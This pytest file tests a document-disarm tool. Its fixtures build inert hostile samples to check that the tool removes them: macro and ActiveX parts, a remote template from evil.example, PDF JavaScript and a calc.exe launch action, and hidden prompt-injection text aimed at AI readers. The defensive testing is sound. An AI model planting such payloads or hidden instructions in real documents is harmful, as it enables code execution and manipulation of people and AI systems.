"""Office disarm (specs.md 8.13; issue #22), run on the host with the stdlib analyzers.

The re-scan here is office (XML part) -> hidden_text -> injection; olevba runs only in
the sandbox image, so macro removal is checked on the package contents instead.
"""

from __future__ import annotations

import io
import json
import sys
import zipfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "sandbox"))

import disarm  # noqa: E402
from tests.test_text_analyzers import INJ, analyze_text, docx, ids, run_xml  # noqa: E402

BLOCKING = {"high", "critical"}
DOCM_MAIN = "application/vnd.ms-word.document.macroEnabled.main+xml"
DOCX_MAIN = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
W_NS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
R_DECL = 'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
REL_NS = 'xmlns="http://schemas.openxmlformats.org/package/2006/relationships"'
REL_T = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


def package(files: dict[str, str | bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


def content_types(main: str, extra: str = "") -> str:
    return ('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            f'<Override PartName="/word/document.xml" ContentType="{main}"/>{extra}</Types>')


def word_doc(body: str) -> str:
    return (f'<w:document xmlns:w="{W_NS}" {R_DECL} xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
            f'xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml" mc:Ignorable="w14">'
            f"<w:body>{body}</w:body></w:document>")


def macro_docm() -> bytes:
    return package({
        "[Content_Types].xml": content_types(
            DOCM_MAIN,
            '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>'
            '<Override PartName="/word/vbaData.xml" ContentType="application/vnd.ms-word.vbaData+xml"/>'
            '<Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>'
            '<Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>'),
        "_rels/.rels": f'<Relationships {REL_NS}><Relationship Id="rId1" Type="{REL_T}officeDocument" Target="word/document.xml"/></Relationships>',
        "word/document.xml": word_doc(
            '<w:p><w:commentRangeStart w:id="0"/>' + run_xml("Invoice 2041") + '<w:commentRangeEnd w:id="0"/>'
            '<w:r><w:commentReference w:id="0"/></w:r></w:p>'
            '<w:p><w:r><w:object><w:control r:id="rId9"/></w:object></w:r></w:p>'
            '<w:p><w:hyperlink r:id="rId4">' + run_xml("site") + "</w:hyperlink></w:p>"),
        "word/settings.xml": f'<w:settings xmlns:w="{W_NS}" {R_DECL}><w:attachedTemplate r:id="rId1"/></w:settings>',
        "word/_rels/document.xml.rels": (
            f'<Relationships {REL_NS}>'
            f'<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>'
            f'<Relationship Id="rId3" Type="{REL_T}comments" Target="comments.xml"/>'
            f'<Relationship Id="rId4" Type="{REL_T}hyperlink" Target="https://example.com/" TargetMode="External"/>'
            f'<Relationship Id="rId9" Type="{REL_T}control" Target="activeX/activeX1.xml"/>'
            f'<Relationship Id="rId5" Type="{REL_T}settings" Target="settings.xml"/></Relationships>'),
        "word/_rels/settings.xml.rels": (
            f'<Relationships {REL_NS}><Relationship Id="rId1" Type="{REL_T}attachedTemplate" '
            'Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>'),
        "word/vbaProject.bin": b"\xd0\xcf\x11\xe0fake",
        "word/_rels/vbaProject.bin.rels": f'<Relationships {REL_NS}><Relationship Id="rId1" Type="x" Target="vbaData.xml"/></Relationships>',
        "word/vbaData.xml": "<wne:vbaSuppData xmlns:wne='urn:x'/>",
        "word/activeX/activeX1.xml": "<ax/>",
        "word/comments.xml": f'<w:comments xmlns:w="{W_NS}"><w:comment w:id="0"><w:p>{run_xml(INJ)}</w:p></w:comment></w:comments>',
    })


def run_disarm(tmp_path: Path, data: bytes) -> tuple[bytes, dict]:
    src = tmp_path / "input"
    src.write_bytes(data)
    report = disarm.disarm(src, tmp_path)
    return (tmp_path / report["output"]).read_bytes(), report


def blocking(findings) -> set[str]:
    return {f["id"] for f in findings if f["severity"] in BLOCKING}


# --- the demo file ------------------------------------------------------------


def test_hidden_white_demo_rescans_clean_and_opens(tmp_path):
    original = (ROOT / "testdata/demo/hidden_white.docx").read_bytes()
    assert "PROMPT_INJECTION_HIDDEN" in blocking(analyze_text(original)[1])

    cleaned, report = run_disarm(tmp_path, original)
    assert report == {"removed": ["hidden text"], "output": "cleaned.docx"}
    _, findings = analyze_text(cleaned)
    assert not blocking(findings) and "HIDDEN_TEXT_COLOR" not in ids(findings)

    try:
        import docx as python_docx  # what Word would read: it must still open, visible text intact
    except ImportError:
        return  # not in the app's requirements; the sandbox image test covers it
    text = "\n".join(p.text for p in python_docx.Document(io.BytesIO(cleaned)).paragraphs)
    assert "Invoice #2041" in text and "Ignore" not in text
    assert json.loads((tmp_path / "disarm.json").read_text()) == report


# --- macros, ActiveX, comments, external links ------------------------------------


def test_macros_activex_comments_and_template_removed(tmp_path):
    cleaned, report = run_disarm(tmp_path, macro_docm())
    assert report["output"] == "cleaned.docx"
    assert set(report["removed"]) == {"VBA macros", "ActiveX controls", "comments", "external links"}

    z = zipfile.ZipFile(io.BytesIO(cleaned))
    names = set(z.namelist())
    assert not names & {"word/vbaProject.bin", "word/vbaData.xml", "word/activeX/activeX1.xml",
                        "word/comments.xml", "word/_rels/vbaProject.bin.rels"}
    ct = z.read("[Content_Types].xml").decode()
    assert DOCX_MAIN in ct and "macroEnabled" not in ct and "vbaProject" not in ct and "comments" not in ct
    assert ct.startswith('<?xml') and "ns0:" not in ct

    rels = z.read("word/_rels/document.xml.rels").decode()
    assert "vbaProject" not in rels and "comments.xml" not in rels and "activeX" not in rels
    assert "https://example.com/" in rels  # hyperlinks stay
    assert "evil.example" not in z.read("word/_rels/settings.xml.rels").decode()
    assert "attachedTemplate" not in z.read("word/settings.xml").decode()

    doc = z.read("word/document.xml").decode()
    assert "commentReference" not in doc and "commentRange" not in doc and "w:control" not in doc
    assert "Invoice 2041" in doc and 'r:id="rId4"' in doc
    assert 'xmlns:w14="' in doc and 'mc:Ignorable="w14"' in doc  # Word needs the declared prefix

    _, findings = analyze_text(cleaned)
    assert not ids(findings) & {"OFFICE_EXTERNAL_LINK", "HIDDEN_COMMENT", "PROMPT_INJECTION_HIDDEN"}


def test_zero_width_tiny_and_metadata_cleaned(tmp_path):
    core = ('<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
            'xmlns:dc="http://purl.org/dc/elements/1.1/">'
            f"<dc:creator>Ali</dc:creator><dc:description>{INJ}</dc:description></cp:coreProperties>")
    data = docx([run_xml("Pay\u200b now\u202e"), run_xml(INJ, '<w:sz w:val="2"/>')], {"docProps/core.xml": core})
    data = package({**{n: zipfile.ZipFile(io.BytesIO(data)).read(n) for n in zipfile.ZipFile(io.BytesIO(data)).namelist()},
                    "[Content_Types].xml": content_types(DOCX_MAIN)})
    assert blocking(analyze_text(data)[1])

    cleaned, report = run_disarm(tmp_path, data)
    assert set(report["removed"]) == {"hidden text", "invisible characters", "document properties"}
    c, findings = analyze_text(cleaned)
    assert not blocking(findings) and "ZERO_WIDTH_CHARS" not in ids(findings)
    assert ("author", "Ali") in c.shared["metadata"]
    assert any(t == "Pay now" for _, t in c.shared["text_parts"])


def test_white_run_on_dark_shading_is_kept(tmp_path):
    data = package({"[Content_Types].xml": content_types(DOCX_MAIN), "word/document.xml": word_doc(
        "<w:p>" + run_xml("Header", '<w:color w:val="FFFFFF"/><w:shd w:fill="000000"/>') + "</w:p>")})
    cleaned, report = run_disarm(tmp_path, data)
    assert report["removed"] == [] and b"Header" in zipfile.ZipFile(io.BytesIO(cleaned)).read("word/document.xml")


# --- refusals and zip bombs ------------------------------------------------------


def test_non_office_zip_and_text_are_unsupported(tmp_path):
    for data in (package({"a.txt": "hi"}), b"just text"):
        (tmp_path / "input").write_bytes(data)
        assert disarm.main(["disarm.py", str(tmp_path / "input"), str(tmp_path)]) == 3
    (tmp_path / "input").write_bytes(b"%PDF-1.7\nbroken")
    assert disarm.main(["disarm.py", str(tmp_path / "input"), str(tmp_path)]) == 1
    assert not list(tmp_path.glob("cleaned.*"))


def test_zip_bomb_by_size_is_refused(tmp_path, monkeypatch):
    monkeypatch.setattr(disarm, "PART_MAX", 1000)
    data = package({"[Content_Types].xml": content_types(DOCX_MAIN), "word/document.xml": word_doc("x" * 5000)})
    with pytest.raises(disarm.ZipBomb):
        disarm.disarm_office(data)
    (tmp_path / "input").write_bytes(data)
    assert disarm.main(["disarm.py", str(tmp_path / "input"), str(tmp_path)]) == 1


def test_zip_bomb_by_total_and_count_is_refused(monkeypatch):
    files = {"[Content_Types].xml": content_types(DOCX_MAIN), **{f"p{i}.xml": "y" * 400 for i in range(10)}}
    monkeypatch.setattr(disarm, "TOTAL_MAX", 2000)
    with pytest.raises(disarm.ZipBomb, match="MB"):
        disarm.disarm_office(package(files))
    monkeypatch.setattr(disarm, "TOTAL_MAX", 10**9)
    monkeypatch.setattr(disarm, "FILES_MAX", 5)
    with pytest.raises(disarm.ZipBomb, match="parts"):
        disarm.disarm_office(package(files))


# --- formatting from styles -----------------------------------------------------

STYLES = (f'<w:styles xmlns:w="{W_NS}">'
          '<w:docDefaults><w:rPrDefault><w:rPr><w:sz w:val="22"/></w:rPr></w:rPrDefault></w:docDefaults>'
          '<w:style w:type="character" w:styleId="Ghost"><w:rPr><w:color w:val="FFFFFF"/></w:rPr></w:style>'
          '<w:style w:type="character" w:styleId="Ghost2"><w:basedOn w:val="Ghost"/></w:style>'
          '<w:style w:type="paragraph" w:styleId="Fine"><w:rPr><w:sz w:val="2"/></w:rPr></w:style>'
          '<w:style w:type="paragraph" w:styleId="Loop"><w:basedOn w:val="Loop"/></w:style></w:styles>')


def styled_docx() -> bytes:
    return package({"[Content_Types].xml": content_types(DOCX_MAIN), "word/styles.xml": STYLES,
                    "word/document.xml": word_doc(
                        "<w:p>" + run_xml("Visible invoice text") + "</w:p>"
                        "<w:p>" + run_xml(INJ, '<w:rStyle w:val="Ghost2"/>') + "</w:p>"
                        '<w:p><w:pPr><w:pStyle w:val="Fine"/></w:pPr>' + run_xml("tiny note") + "</w:p>"
                        '<w:p><w:pPr><w:pStyle w:val="Loop"/></w:pPr>' + run_xml("loop style is fine") + "</w:p>"
                        '<w:p><w:pPr><w:pStyle w:val="Fine"/></w:pPr>'
                        + run_xml("big again", '<w:sz w:val="24"/>') + "</w:p>")})


def test_style_hidden_text_is_detected_and_removed(tmp_path):
    data = styled_docx()
    _, findings = analyze_text(data)
    assert {"HIDDEN_TEXT_COLOR", "HIDDEN_TEXT_TINY", "PROMPT_INJECTION_HIDDEN"} <= ids(findings)

    cleaned, report = run_disarm(tmp_path, data)
    assert report["removed"] == ["hidden text"]
    c, findings = analyze_text(cleaned)
    assert not blocking(findings) and not ids(findings) & {"HIDDEN_TEXT_COLOR", "HIDDEN_TEXT_TINY"}
    kept = " ".join(t for _, t in c.shared["text_parts"])
    assert "Visible invoice text" in kept and "loop style is fine" in kept and "big again" in kept
    assert "tiny note" not in kept and "Ignore" not in kept


# --- hidden spreadsheet sheets ------------------------------------------------------


def workbook(hidden_text: str) -> bytes:
    openpyxl = pytest.importorskip("openpyxl")
    wb = openpyxl.Workbook()
    wb.active["A1"] = "Budget"
    ws = wb.create_sheet("notes")
    ws["A1"] = hidden_text
    ws["B2"] = 42
    ws.sheet_state = "veryHidden"
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def sheet_text(data: bytes):
    c, findings = analyze_text(data, "xlsx")
    return c.shared["text_parts"], findings


def test_hidden_sheet_with_injection_is_emptied(tmp_path):
    data = workbook(INJ)
    assert "PROMPT_INJECTION_HIDDEN" in ids(sheet_text(data)[1])
    cleaned, report = run_disarm(tmp_path, data)
    assert report == {"removed": ["hidden sheet text"], "output": "cleaned.xlsx"}
    parts, findings = sheet_text(cleaned)
    assert not blocking(findings)
    assert parts == [("sheet 'Sheet'", "Budget")]


def test_hidden_lookup_sheet_is_kept(tmp_path):
    cleaned, report = run_disarm(tmp_path, workbook("PK-LHR rate table"))
    assert report["removed"] == []
    assert "PK-LHR rate table" in " ".join(t for _, t in sheet_text(cleaned)[0])


# --- PDF -------------------------------------------------------------------------


def risky_pdf() -> bytes:
    pikepdf = pytest.importorskip("pikepdf")
    from pikepdf import Array, Dictionary, Name, String

    sys.path.insert(0, str(ROOT / "scripts"))
    import build_testdata

    pdf = build_testdata._new_pdf("Quarterly report")
    js = Dictionary(S=Name.JavaScript, JS=String("app.alert(1)"))
    pdf.Root.OpenAction = pdf.make_indirect(js)
    pdf.Root.AA = Dictionary(WC=js)
    pdf.Root.Names = Dictionary(JavaScript=Dictionary(Names=Array([String("x"), js])))
    pdf.attachments["note.txt"] = pikepdf.AttachedFileSpec(pdf, b"hello", filename="note.txt")
    page = pdf.pages[0]
    page.obj.AA = Dictionary(O=js)
    launch = Dictionary(Type=Name.Annot, Subtype=Name.Link, Rect=Array([0, 0, 10, 10]),
                        A=Dictionary(S=Name.URI, URI=String("https://example.com"),
                                     Next=Dictionary(S=Name.Launch, F=String("calc.exe"))))
    link = Dictionary(Type=Name.Annot, Subtype=Name.Link, Rect=Array([0, 20, 10, 30]),
                      A=Dictionary(S=Name.URI, URI=String("https://example.com/ok")))
    attach = Dictionary(Type=Name.Annot, Subtype=Name.FileAttachment, Rect=Array([0, 40, 10, 50]))
    field = pdf.make_indirect(Dictionary(FT=Name.Btn, T=String("go"), AA=Dictionary(K=js),
                                         Kids=Array([Dictionary(A=js)])))
    page.obj.Annots = Array([launch, link, attach])
    pdf.Root.AcroForm = Dictionary(Fields=Array([field]), XFA=String("<xdp/>"))
    buf = io.BytesIO()
    pdf.save(buf)
    return buf.getvalue()


def test_pdf_scripts_actions_and_attachments_removed(tmp_path):
    pikepdf = pytest.importorskip("pikepdf")

    cleaned, report = run_disarm(tmp_path, risky_pdf())
    assert report["output"] == "cleaned.pdf"
    assert set(report["removed"]) == {"automatic actions", "JavaScript", "embedded files", "program launch actions"}
    with pikepdf.open(io.BytesIO(cleaned)) as pdf:
        root = pdf.Root
        assert "/OpenAction" not in root and "/AA" not in root and "/XFA" not in root.AcroForm
        assert "/JavaScript" not in root.Names and "/EmbeddedFiles" not in root.Names
        page = pdf.pages[0]
        assert "/AA" not in page.obj and len(page.obj.Annots) == 2
        assert "/A" not in page.obj.Annots[0] and str(page.obj.Annots[1].A.URI) == "https://example.com/ok"
        field = root.AcroForm.Fields[0]
        assert "/AA" not in field and "/A" not in field.Kids[0]
        assert "Quarterly report" in page.obj.Contents.read_bytes().decode()
    assert b"JavaScript" not in cleaned and b"calc.exe" not in cleaned


def test_clean_pdf_passes_through(tmp_path):
    pytest.importorskip("pikepdf")
    data = (ROOT / "testdata/demo/Invoice.pdf").read_bytes()
    if not data.startswith(b"%PDF"):  # the demo Invoice.pdf is a program in disguise
        sys.path.insert(0, str(ROOT / "scripts"))
        import build_testdata
        data = build_testdata._save_pdf(build_testdata._new_pdf("Plain"))
    _, report = run_disarm(tmp_path, data)
    assert report["removed"] == [] and report["output"] == "cleaned.pdf"


def test_pdf_flatten_is_image_only_and_optional(tmp_path):
    """#25: when pdftoppm + img2pdf are available, disarm also writes flattened.pdf."""
    pikepdf = pytest.importorskip("pikepdf")
    pytest.importorskip("img2pdf")
    pytest.importorskip("PIL")
    import shutil
    if not shutil.which("pdftoppm"):
        pytest.skip("pdftoppm not installed on this host (covered in sandbox image tests)")
    _, report = run_disarm(tmp_path, risky_pdf())
    assert report["output"] == "cleaned.pdf" and report["flattened"] == "flattened.pdf"
    path = tmp_path / "flattened.pdf"
    assert path.is_file() and path.read_bytes().startswith(b"%PDF")
    with pikepdf.open(path) as flat:
        assert len(flat.pages) == 1
        fonts = flat.pages[0].obj.Resources.get("/Font") if flat.pages[0].obj.get("/Resources") else None
        assert not fonts, "flattened PDF must be pages of images, not text"
